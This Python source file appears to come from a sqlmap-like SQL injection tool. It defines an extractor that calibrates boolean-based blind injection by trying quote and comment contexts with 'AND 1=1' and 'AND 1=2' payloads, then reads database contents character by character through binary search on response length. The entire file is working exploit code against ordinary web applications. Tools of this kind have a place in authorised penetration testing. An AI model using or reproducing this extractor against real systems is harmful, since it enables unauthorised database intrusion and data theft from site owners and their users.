from typing import Optional
from loguru import logger as log
from sqmapx.core.dbms import DBMS

QUOTE_CONTEXTS = [
    ("'", "--"),
    ("", "--"),
    ('"', "--"),
    ("')", "--"),
]


class Extractor:
    def __init__(self, requester, method, url, param, params, dbms_name,
                 true_marker: int = 0, false_marker: int = 0, max_len: int = 200):
        self.req = requester
        self.method = method
        self.url = url
        self.param = param
        self.params = params
        self.dbms = DBMS(dbms_name or "sqlite")
        self.true_len = true_marker
        self.false_len = false_marker
        self.threshold = 0
        self.base_value = ""
        self.quote_char = "'"
        self.comment = "--"
        self.baseline = 0
        self.max_len = max_len

    async def _send(self, payload: str) -> Optional[int]:
        p = dict(self.params)
        p[self.param] = payload
        if self.method == "GET":
            r = await self.req.request("GET", self.url, params=p)
        else:
            r = await self.req.request(self.method, self.url, data=p)
        return r["length"] if r is not None else None

    def _is_true(self, length: int) -> bool:
        if self.true_len > self.false_len:
            return length > self.threshold
        return length < self.threshold

    async def _check(self, sql: str) -> bool:
        payload = f"{self.base_value}{self.quote_char} AND {sql}{self.comment}"
        for attempt in range(3):
            length = await self._send(payload)
            if length is not None:
                return self._is_true(length)
            log.debug(f"Extraction request failed (attempt {attempt + 1}/3): {payload[:60]}")
        raise RuntimeError("Target became unreachable during boolean extraction")

    async def _extract_char(self, expr: str, pos: int) -> Optional[str]:
        sub = self.dbms.substr(expr, pos, 1)
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            sql = f"({self.dbms.ascii_expr(sub)} > {mid})"
            if await self._check(sql):
                lo = mid + 1
            else:
                hi = mid
        if lo < 32 or lo > 126:
            return None
        return chr(lo)

    async def extract_string(self, expr: str, max_len: int = None) -> str:
        if max_len is None:
            max_len = self.max_len
        result = []
        for pos in range(1, max_len + 1):
            sql_len = f"LENGTH({expr}) >= {pos}"
            if self.dbms.name == "mssql":
                sql_len = f"LEN({expr}) >= {pos}"
            if not await self._check(sql_len):
                break
            ch = await self._extract_char(expr, pos)
            if ch is None:
                break
            result.append(ch)
            log.debug(f"pos {pos}: '{ch}' -> {''.join(result)}")
        return "".join(result)

    async def calibrate(self) -> bool:
        for quote_char, comment in QUOTE_CONTEXTS:
            for base in ["1", "2", "3", "0", ""]:
                p = dict(self.params)
                p[self.param] = base
                b = (await self.req.request("GET", self.url, params=p) if self.method == "GET"
                     else await self.req.request(self.method, self.url, data=p))
                if not b:
                    continue
                self.baseline = b["length"]

                p[self.param] = f"{base}{quote_char} AND 1=1{comment}"
                t = (await self.req.request("GET", self.url, params=p) if self.method == "GET"
                     else await self.req.request(self.method, self.url, data=p))

                p[self.param] = f"{base}{quote_char} AND 1=2{comment}"
                f = (await self.req.request("GET", self.url, params=p) if self.method == "GET"
                     else await self.req.request(self.method, self.url, data=p))

                if t and f and t["length"] != f["length"]:
                    self.true_len = t["length"]
                    self.false_len = f["length"]
                    self.threshold = (t["length"] + f["length"]) // 2
                    self.base_value = base
                    self.quote_char = quote_char
                    self.comment = comment
                    log.success(
                        f"Calibrated with base='{base}' quote='{quote_char}': "
                        f"true={t['length']} false={f['length']}"
                    )
                    return True
        log.warning("Calibration failed after trying all base values and quote contexts")
        return False
